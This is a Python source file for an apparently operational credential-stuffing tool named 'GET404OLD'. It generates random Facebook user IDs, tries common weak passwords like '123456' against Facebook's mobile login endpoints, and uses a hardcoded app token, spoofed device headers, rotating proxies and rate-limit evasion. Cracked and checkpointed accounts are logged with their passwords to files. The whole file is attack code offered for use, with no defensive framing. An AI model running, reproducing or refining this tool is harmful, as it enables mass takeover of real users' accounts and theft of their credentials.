import argparse
import csv
import json
import os
import random
import sys
import threading
import time
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, timedelta

import requests

requests.urllib3.disable_warnings()

SCRIPT_NAME = "GET404OLD"
BRAND_NAME = "Iam404ali"
VERSION = "4.1"

DEFAULT_PASSWORDS_M1 = ("123456", "1234567", "12345678", "123456789")
DEFAULT_PASSWORDS_M2 = ("123456", "123123", "1234567", "12345678", "123456789")

state_lock = threading.Lock()
io_lock = threading.Lock()
stop_event = threading.Event()

oks = []
cps = []
processed_uids = set()
error_breakdown = {"timeout": 0, "http_429": 0, "json_err": 0, "other": 0}
loop_count = 0
start_time = 0.0
last_render = 0.0

# ANSI colors
R = "\033[38;5;196m"
G = "\033[38;5;46m"
Y = "\033[38;5;220m"
C = "\033[38;5;51m"
M = "\033[38;5;141m"
W = "\033[1;37m"
RESET = "\033[0m"


class ProxyPool:
    def __init__(self, proxies=None):
        self._proxies = [p.strip() for p in (proxies or []) if p.strip()]
        self._bad = set()
        self._idx = 0
        self._lock = threading.Lock()

    @property
    def enabled(self):
        return len(self._proxies) > 0

    def next_proxy(self):
        if not self._proxies:
            return None
        with self._lock:
            alive = [p for p in self._proxies if p not in self._bad]
            if not alive:
                self._bad.clear()
                alive = self._proxies
            proxy = alive[self._idx % len(alive)]
            self._idx += 1
        return {"http": proxy, "https": proxy}

    def mark_bad(self, proxy_dict):
        if not proxy_dict:
            return
        raw = proxy_dict.get("https") or proxy_dict.get("http")
        if raw:
            with self._lock:
                self._bad.add(raw)


class AdaptivePacer:
    """Backs off automatically on rate limits and recovers gradually."""

    def __init__(self, base_delay=0.0, max_delay=3.0):
        self.delay = base_delay
        self.base_delay = base_delay
        self.max_delay = max_delay
        self.streak_429 = 0
        self._lock = threading.Lock()

    def on_throttle(self):
        with self._lock:
            self.streak_429 += 1
            self.delay = min(self.max_delay, max(0.25, self.delay * 1.75 + 0.2))

    def on_success(self):
        with self._lock:
            self.streak_429 = 0
            if self.delay > self.base_delay:
                self.delay = max(self.base_delay, self.delay * 0.85)

    def wait(self):
        with self._lock:
            d = self.delay
        if d > 0:
            time.sleep(min(d + random.uniform(0, 0.15), self.max_delay))


def clear():
    os.system("cls" if "win" in sys.platform else "clear")


def set_title(text):
    sys.stdout.write(f"\x1b]2;{text}\x07")
    sys.stdout.flush()


def banner():
    clear()
    set_title(f"{SCRIPT_NAME} v{VERSION} | {BRAND_NAME}")
    print(f"""{G}
+================================================================+
|  ____ _____ _____ _  _    ___  _  _   ___  _     ____          |
| / ___| ____|_   _| || |  / _ \\| || | / _ \\| |   |  _ \\         |
|| |  _|  _|   | | | || |_| | | | || || | | | |   | | | |        |
|| |_| | |___  | | |__   _| |_| |__   _| |_| | |___| |_| |        |
| \\____|_____| |_|    |_|  \\___/   |_|  \\___/|_____|____/         |
+================================================================+
| Script  : {W}{SCRIPT_NAME} v{VERSION}{G}      | Brand : {W}{BRAND_NAME}{G}               |
| Engine  : Pooled + Resume   | Nav   : 100% Numeric           |
+================================================================+{RESET}""")


def creation_year(uid):
    uid = str(uid)
    if len(uid) == 15:
        if uid.startswith((
            "1000000000", "100000000", "10000000",
            "1000000", "1000001", "1000002", "1000003", "1000004", "1000005",
        )):
            return "2009"
        if uid.startswith(("1000006", "1000007", "1000008", "1000009", "100001")):
            return "2010"
        if uid.startswith(("100002", "100003")):
            return "2011"
        if uid.startswith("100004"):
            return "2012"
        if uid.startswith(("100005", "100006")):
            return "2013"
        if uid.startswith(("100007", "100008")):
            return "2014"
        if uid.startswith("100009"):
            return "2015"
        if uid.startswith("10001"):
            return "2016"
        if uid.startswith("10002"):
            return "2017"
        if uid.startswith("10003"):
            return "2018"
        if uid.startswith("10004"):
            return "2019"
        if uid.startswith("10005"):
            return "2020"
        if uid.startswith("10006"):
            return "2021"
        if uid.startswith(("10007", "10008")):
            return "2022"
        if uid.startswith("10009"):
            return "2023"
        return "OLD"
    if len(uid) in (9, 10):
        return "2008"
    if len(uid) == 8:
        return "2007"
    if len(uid) == 7:
        return "2006"
    if len(uid) == 14 and uid.startswith("61"):
        return "2024"
    return "UNK"


def random_ua():
    major = random.randint(120, 141)
    build = random.randint(4500, 7400)
    patch = random.randint(10, 220)
    win = random.choice(["10.0", "11.0"])
    return (
        f"Mozilla/5.0 (Windows NT {win}; Win64; x64) "
        f"AppleWebKit/537.36 (KHTML, like Gecko) "
        f"Chrome/{major}.0.{build}.{patch} Safari/537.36"
    )


def get_output_dir():
    preferred = f"/sdcard/{SCRIPT_NAME}"
    try:
        os.makedirs(preferred, exist_ok=True)
        probe = os.path.join(preferred, ".probe")
        with open(probe, "w", encoding="utf-8") as f:
            f.write("1")
        os.remove(probe)
        return preferred
    except OSError:
        fallback = os.path.join(os.getcwd(), f"{SCRIPT_NAME}_results")
        os.makedirs(fallback, exist_ok=True)
        return fallback


def load_lines_file(path):
    if not path or not os.path.exists(path):
        return []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [ln.strip() for ln in f if ln.strip() and not ln.strip().startswith("#")]


def save_state(out_dir, run_id, mode_label, method_code, total):
    state_path = os.path.join(out_dir, f"{SCRIPT_NAME}-state.json")
    with state_lock:
        payload = {
            "script": SCRIPT_NAME,
            "version": VERSION,
            "run_id": run_id,
            "mode": mode_label,
            "method": method_code,
            "total": total,
            "processed_count": len(processed_uids),
            "ok_count": len(oks),
            "cp_count": len(cps),
            "errors": dict(error_breakdown),
            "processed_uids": sorted(processed_uids)[-50000:],
            "updated_at": datetime.now().isoformat(timespec="seconds"),
        }
    tmp_path = state_path + ".tmp"
    with io_lock:
        with open(tmp_path, "w", encoding="utf-8") as f:
            json.dump(payload, f, indent=2)
        os.replace(tmp_path, state_path)


def load_state(out_dir):
    state_path = os.path.join(out_dir, f"{SCRIPT_NAME}-state.json")
    if not os.path.exists(state_path):
        return None
    try:
        with open(state_path, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return None


def save_record(out_dir, category, uid, pw, method_name, detail=""):
    stamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    year = creation_year(uid)
    txt_path = os.path.join(out_dir, f"{SCRIPT_NAME}-{category}.txt")
    csv_path = os.path.join(out_dir, f"{SCRIPT_NAME}-results.csv")
    txt_line = f"{uid}|{pw}|{year}|{method_name}|{detail}|{stamp}\n"

    with io_lock:
        with open(txt_path, "a", encoding="utf-8") as f:
            f.write(txt_line)
        write_header = not os.path.exists(csv_path)
        with open(csv_path, "a", newline="", encoding="utf-8") as cf:
            writer = csv.writer(cf)
            if write_header:
                writer.writerow(["status", "uid", "password", "year", "method", "detail", "timestamp"])
            writer.writerow([category, uid, pw, year, method_name, detail, stamp])


def parse_json_safe(resp):
    try:
        return resp.json()
    except ValueError:
        try:
            return json.loads(resp.text)
        except Exception:
            return None


def classify_response(payload):
    if not isinstance(payload, dict):
        return "ERR_JSON", ""
    if payload.get("session_key") or payload.get("access_token"):
        return "OK", "ACTIVE_SESSION"

    err = payload.get("error")
    if isinstance(err, dict):
        code = err.get("code")
        subcode = err.get("error_subcode")
        msg = str(err.get("message", "")).lower()
        user_msg = str(err.get("error_user_msg", "")).lower()
        combined = f"{msg} {user_msg}"

        if code == 401 or subcode in (450, 451, 452, 459, 490):
            return "CP", f"CHECKPOINT_{code or subcode}"
        if any(k in combined for k in ("checkpoint", "temporarily locked", "confirm your identity")):
            return "CP", "CHECKPOINT_MSG"
        if any(k in combined for k in ("too many requests", "rate limit", "temporarily blocked")):
            return "THROTTLE", "RATE_LIMIT"
        return "NO", "AUTH_REJECTED"
    return "NO", ""


def generate_uids(mode, series_choice, limit):
    uids = []
    seen = set()
    while len(uids) < limit:
        if mode == "1":
            upper = 1999999999 if series_choice == "1" else 4999999999
            uid = "10000" + str(random.randint(1000000000, upper))
        elif mode == "2":
            prefix = random.choice(["100003", "100004"])
            uid = prefix + "".join(random.choices("0123456789", k=9))
        else:
            uid = "1000004" + "".join(random.choices("0123456789", k=8))
        if uid not in seen:
            seen.add(uid)
            uids.append(uid)
    return uids


def print_hit(tag, uid, pw, detail):
    yr = creation_year(uid)
    color = G if tag == "OK" else Y
    with io_lock:
        sys.stdout.write("\r" + " " * 100 + "\r")
        print(f"{color}[{tag}] {W}{uid} {C}| {color}{pw} {C}| {M}{yr} {C}| {detail}{RESET}")
        sys.stdout.flush()


def render_dashboard(method_label, total, pacer, force=False):
    global last_render
    now = time.time()
    if not force and (now - last_render) < 0.15:
        return
    last_render = now

    with state_lock:
        done = loop_count
        ok_n = len(oks)
        cp_n = len(cps)
        err_n = sum(error_breakdown.values())

    elapsed = max(now - start_time, 0.001)
    speed = done / elapsed
    rem = max(total - done, 0)
    eta_sec = int(rem / speed) if speed > 0.05 else 0
    eta = str(timedelta(seconds=eta_sec))
    pct = (done / total * 100) if total else 0.0
    hit_rate = ((ok_n + cp_n) / done * 100) if done else 0.0

    with io_lock:
        sys.stdout.write(
            f"\r{C}[{method_label}]{RESET} "
            f"{W}{done}/{total}{RESET} ({Y}{pct:.1f}%{RESET}) | "
            f"{G}OK:{ok_n}{RESET} {Y}CP:{cp_n}{RESET} {R}ERR:{err_n}{RESET} | "
            f"Hit:{M}{hit_rate:.2f}%{RESET} | {C}{speed:.1f}/s{RESET} | "
            f"ETA:{W}{eta}{RESET} | Delay:{Y}{pacer.delay:.2f}s{RESET}"
        )
        sys.stdout.flush()


def attempt_m1(uid, session, passwords, proxy_dict, pacer):
    headers = {
        "User-Agent": random_ua(),
        "Content-Type": "application/x-www-form-urlencoded",
        "Host": "graph.facebook.com",
        "X-FB-Net-HNI": str(random.randint(20000, 49999)),
        "X-FB-SIM-HNI": str(random.randint(20000, 49999)),
        "X-FB-Connection-Type": "MOBILE.LTE",
        "X-FB-HTTP-Engine": "Liger",
    }
    for pw in passwords:
        if stop_event.is_set():
            return None
        pacer.wait()
        data = {
            "adid": str(uuid.uuid4()),
            "format": "json",
            "device_id": str(uuid.uuid4()),
            "cpl": "true",
            "family_device_id": str(uuid.uuid4()),
            "credentials_type": "device_based_login_password",
            "error_detail_type": "button_with_disabled",
            "source": "device_based_login",
            "email": uid,
            "password": pw,
            "access_token": "350685531728|62f8ce9f74b12f84c123cc23437a4a32",
            "generate_session_cookies": "1",
            "locale": "en_US",
            "client_country_code": "US",
            "method": "auth.login",
            "fb_api_req_friendly_name": "authenticate",
            "api_key": "882a8490361da98702bf97a021ddc14d",
        }
        resp = session.post(
            "https://b-graph.facebook.com/auth/login",
            data=data,
            headers=headers,
            proxies=proxy_dict,
            allow_redirects=False,
            timeout=12,
        )
        if resp.status_code == 429:
            pacer.on_throttle()
            return ("ERR_429", "", "HTTP_429")
        payload = parse_json_safe(resp)
        status, detail = classify_response(payload)
        if status == "THROTTLE":
            pacer.on_throttle()
            return ("ERR_429", "", detail)
        if status in ("OK", "CP"):
            pacer.on_success()
            return (status, pw, detail)
        if status == "ERR_JSON":
            return ("ERR_JSON", "", "BAD_JSON")
    pacer.on_success()
    return None


def attempt_m2(uid, session, passwords, proxy_dict, pacer):
    headers = {
        "x-fb-connection-bandwidth": str(random.randint(20000000, 35000000)),
        "x-fb-sim-hni": str(random.randint(20000, 49999)),
        "x-fb-net-hni": str(random.randint(20000, 49999)),
        "x-fb-connection-quality": "EXCELLENT",
        "x-fb-connection-type": "cell.CTRadioAccessTechnologyHSDPA",
        "User-Agent": random_ua(),
        "x-fb-http-engine": "Liger",
    }
    for pw in passwords:
        if stop_event.is_set():
            return None
        pacer.wait()
        params = {
            "format": "json",
            "email": uid,
            "password": pw,
            "credentials_type": "device_based_login_password",
            "generate_session_cookies": "1",
            "error_detail_type": "button_with_disabled",
            "source": "device_based_login",
            "meta_inf_fbmeta": " ",
            "currently_logged_in_userid": "0",
            "method": "GET",
            "locale": "en_US",
            "client_country_code": "US",
            "access_token": "350685531728|62f8ce9f74b12f84c123cc23437a4a32",
            "fb_api_req_friendly_name": "authenticate",
            "cpl": "true",
        }
        resp = session.get(
            "https://b-api.facebook.com/method/auth.login",
            params=params,
            headers=headers,
            proxies=proxy_dict,
            timeout=12,
        )
        if resp.status_code == 429:
            pacer.on_throttle()
            return ("ERR_429", "", "HTTP_429")
        payload = parse_json_safe(resp)
        status, detail = classify_response(payload)
        if status == "THROTTLE":
            pacer.on_throttle()
            return ("ERR_429", "", detail)
        if status in ("OK", "CP"):
            pacer.on_success()
            return (status, pw, detail)
        if status == "ERR_JSON":
            return ("ERR_JSON", "", "BAD_JSON")
    pacer.on_success()
    return None


def worker(uid, method_code, total, passwords, proxy_pool, pacer, out_dir, run_id, mode_label):
    global loop_count
    if stop_event.is_set():
        return

    tls = getattr(worker, "tls", None)
    if tls is None:
        tls = threading.local()
        worker.tls = tls

    session = getattr(tls, "session", None)
    if session is None:
        session = requests.Session()
        adapter = requests.adapters.HTTPAdapter(pool_connections=16, pool_maxsize=32, max_retries=1)
        session.mount("https://", adapter)
        session.mount("http://", adapter)
        tls.session = session

    proxy_dict = proxy_pool.next_proxy() if proxy_pool.enabled else None

    try:
        if method_code == "1":
            result = attempt_m1(uid, session, passwords, proxy_dict, pacer)
            label = "M1"
        else:
            result = attempt_m2(uid, session, passwords, proxy_dict, pacer)
            label = "M2"

        if result:
            status, pw, detail = result
            if status in ("OK", "CP"):
                with state_lock:
                    if status == "OK":
                        oks.append((uid, pw))
                    else:
                        cps.append((uid, pw))
                save_record(out_dir, status, uid, pw, label, detail)
                print_hit(status, uid, pw, detail)
            elif status == "ERR_429":
                proxy_pool.mark_bad(proxy_dict)
                with state_lock:
                    error_breakdown["http_429"] += 1
            elif status == "ERR_JSON":
                with state_lock:
                    error_breakdown["json_err"] += 1
    except requests.Timeout:
        with state_lock:
            error_breakdown["timeout"] += 1
    except Exception:
        proxy_pool.mark_bad(proxy_dict)
        with state_lock:
            error_breakdown["other"] += 1
    finally:
        with state_lock:
            processed_uids.add(uid)
            loop_count += 1
            done_now = loop_count
        if done_now % 250 == 0:
            save_state(out_dir, run_id, mode_label, method_code, total)
        render_dashboard(f"{SCRIPT_NAME}-M{method_code}", total, pacer)


def run_engine(uids, mode_label, method_code, workers, passwords, proxies, resume=False, interactive=True):
    global loop_count, start_time
    stop_event.clear()
    oks.clear()
    cps.clear()
    processed_uids.clear()
    for k in error_breakdown:
        error_breakdown[k] = 0
    loop_count = 0
    start_time = time.time()

    out_dir = get_output_dir()
    if resume:
        prev = load_state(out_dir)
        if prev and isinstance(prev.get("processed_uids"), list):
            skip = set(prev["processed_uids"])
            uids = [u for u in uids if u not in skip]

    total = len(uids)
    run_id = datetime.now().strftime("%Y%m%d_%H%M%S")
    proxy_pool = ProxyPool(proxies)
    pacer = AdaptivePacer(base_delay=0.0, max_delay=3.0)

    banner()
    print(f"{C}[i] Run ID     : {W}{run_id}  |  Mode: {W}{mode_label}")
    print(f"{C}[i] Method     : {W}M{method_code}  |  Threads: {W}{workers}  |  Queue: {W}{total}")
    print(f"{C}[i] Proxies    : {W}{len(proxies)} loaded  |  Passwords: {W}{len(passwords)}")
    print(f"{C}[i] Output Dir : {W}{out_dir}")
    print(f"{Y}[i] Ctrl+C = graceful stop & save checkpoint state.{RESET}")
    print("-" * 64)

    try:
        with ThreadPoolExecutor(max_workers=workers) as pool:
            futures = [
                pool.submit(
                    worker, uid, method_code, total, passwords, proxy_pool, pacer, out_dir, run_id, mode_label
                )
                for uid in uids
            ]
            for fut in as_completed(futures):
                if stop_event.is_set():
                    break
                fut.result()
    except KeyboardInterrupt:
        stop_event.set()
        print(f"\n{Y}[!] Stop requested. Saving checkpoint...{RESET}")

    render_dashboard(f"{SCRIPT_NAME}-M{method_code}", total, pacer, force=True)
    save_state(out_dir, run_id, mode_label, method_code, total)

    elapsed = round(time.time() - start_time, 2)
    summary = {
        "script": SCRIPT_NAME,
        "version": VERSION,
        "run_id": run_id,
        "mode": mode_label,
        "method": f"M{method_code}",
        "processed": loop_count,
        "queue_total": total,
        "ok": len(oks),
        "cp": len(cps),
        "errors": dict(error_breakdown),
        "elapsed_sec": elapsed,
        "output_dir": out_dir,
    }
    summary_path = os.path.join(out_dir, f"{SCRIPT_NAME}-summary.json")
    with open(summary_path, "w", encoding="utf-8") as f:
        json.dump(summary, f, indent=2)

    print("\n" + "=" * 64)
    print(f"{G}RUN SUMMARY - {SCRIPT_NAME}{RESET}")
    print(f"  Processed : {loop_count}/{total}  |  Elapsed: {elapsed}s")
    print(f"  OK / CP   : {G}{len(oks)}{RESET} / {Y}{len(cps)}{RESET}")
    print(
        f"  Errors    : timeout={error_breakdown['timeout']}, "
        f"429={error_breakdown['http_429']}, json={error_breakdown['json_err']}, other={error_breakdown['other']}"
    )
    print(f"  Summary   : {summary_path}")
    print("=" * 64)
    if interactive:
        input(f"{C}Press Enter to return to menu...{RESET}")


def prompt_int(label, default_val, min_val=1, max_val=500000):
    raw = input(f"{C}[?] {label} [{default_val}]: {W}").strip()
    if not raw:
        return default_val
    if raw.isdigit() and min_val <= int(raw) <= max_val:
        return int(raw)
    print(f"{R}[!] Invalid input. Using {default_val}.{RESET}")
    return default_val


def prompt_choice(prompt_text, valid_options, default_val):
    opts_display = "/".join(valid_options)
    while True:
        raw = input(f"{C}[?] {prompt_text} ({opts_display}) [{default_val}]: {W}").strip()
        if not raw:
            return default_val
        if raw in valid_options:
            return raw
        print(f"{R}[!] Invalid choice. Enter one of: {opts_display}.{RESET}")


def menu():
    while True:
        banner()
        print(f"{W}[1]{G} ALL SERIES (2010-2014)")
        print(f"{W}[2]{G} 100003 / 100004 SERIES")
        print(f"{W}[3]{G} 2009-2010 SERIES (1000004x)")
        print(f"{W}[4]{C} Load UIDs from File + Custom Passwords")
        print(f"{W}[5]{M} Resume Last Checkpoint State")
        print(f"{W}[6]{Y} Inspect Saved Logs & Summary")
        print(f"{W}[0]{R} Exit{RESET}")
        print("-" * 64)

        choice = prompt_choice("Select option", ["0", "1", "2", "3", "4", "5", "6"], "1")
        if choice == "0":
            break
        if choice == "6":
            out_dir = get_output_dir()
            banner()
            summary_path = os.path.join(out_dir, f"{SCRIPT_NAME}-summary.json")
            if os.path.exists(summary_path):
                print(open(summary_path, encoding="utf-8").read())
            else:
                print("No summary file yet.")
            input(f"{C}Press Enter...{RESET}")
            continue
        if choice == "5":
            out_dir = get_output_dir()
            prev = load_state(out_dir)
            if not prev:
                print(f"{R}[!] No saved checkpoint state found.{RESET}")
                time.sleep(1.5)
                continue
            print(f"{G}[+] Found state from {prev.get('updated_at')} ({prev.get('processed_count')} done){RESET}")
            limit = prompt_int("New batch UID count to generate & skip-resume", 5000, 1, 200000)
            uids = generate_uids("1", "1", limit)
            prev_method = str(prev.get("method", "1")).replace("M", "")
            method_code = prev_method if prev_method in ("1", "2") else "1"
            run_engine(uids, "RESUME-BATCH", method_code, 40, DEFAULT_PASSWORDS_M1, [], resume=True)
            continue

        print(f"{W}[1]{G} Method 1 (Graph API)")
        print(f"{W}[2]{G} Method 2 (Legacy API)")
        method_code = prompt_choice("Select method", ["1", "2"], "1")
        passwords = DEFAULT_PASSWORDS_M1 if method_code == "1" else DEFAULT_PASSWORDS_M2
        workers = prompt_int("Threads (20-80)", 40, 1, 120)
        proxy_file = input(f"{C}[?] Proxy file path (optional): {W}").strip()
        proxies = load_lines_file(proxy_file)

        if choice == "4":
            uid_file = input(f"{C}[?] UID file path: {W}").strip()
            uids = load_lines_file(uid_file)
            if not uids:
                print(f"{R}[!] UID file empty or missing.{RESET}")
                time.sleep(1.5)
                continue
            pw_raw = input(f"{C}[?] Custom passwords comma-separated (blank=default): {W}").strip()
            if pw_raw:
                passwords = tuple(p.strip() for p in pw_raw.split(",") if p.strip())
            run_engine(uids, "FILE-IMPORT", method_code, workers, passwords, proxies, resume=False)
            continue

        mode = choice
        mode_label = "ALL SERIES" if mode == "1" else ("100003/4 SERIES" if mode == "2" else "2009-2010 SERIES")
        sub = "1"
        if mode == "1":
            print(f"{W}[1]{G} Lower range   {W}[2]{G} Upper range")
            sub = prompt_choice("Select range", ["1", "2"], "1")
        limit = prompt_int("UID limit", 5000, 1, 200000)
        uids = generate_uids(mode, sub, limit)
        run_engine(uids, mode_label, method_code, workers, passwords, proxies, resume=False)


def parse_args():
    p = argparse.ArgumentParser(description=f"{SCRIPT_NAME} v{VERSION}")
    p.add_argument("--mode", choices=["1", "2", "3"], default="1", help="1=all, 2=100003/4, 3=2009-2010")
    p.add_argument("--series-sub", choices=["1", "2"], default="1", help="1=lower, 2=upper")
    p.add_argument("--limit", type=int, default=0)
    p.add_argument("--threads", type=int, default=40)
    p.add_argument("--method", choices=["1", "2"], default="1", help="1=Graph API, 2=Legacy API")
    p.add_argument("--uid-file", default="")
    p.add_argument("--proxy-file", default="")
    p.add_argument("--passwords", default="")
    p.add_argument("--resume", action="store_true")
    return p.parse_args()


if __name__ == "__main__":
    args = parse_args()
    if args.uid_file or args.limit > 0:
        uids = load_lines_file(args.uid_file) if args.uid_file else generate_uids(args.mode, args.series_sub, args.limit)
        pw_list = (
            tuple(x.strip() for x in args.passwords.split(",") if x.strip())
            if args.passwords
            else (DEFAULT_PASSWORDS_M1 if args.method == "1" else DEFAULT_PASSWORDS_M2)
        )
        proxies = load_lines_file(args.proxy_file)
        mode_map = {"1": "ALL", "2": "34", "3": "2009"}
        run_engine(
            uids,
            "CLI-FILE" if args.uid_file else f"CLI-{mode_map[args.mode]}",
            args.method,
            args.threads,
            pw_list,
            proxies,
            resume=args.resume,
            interactive=False,
        )
    else:
        menu()
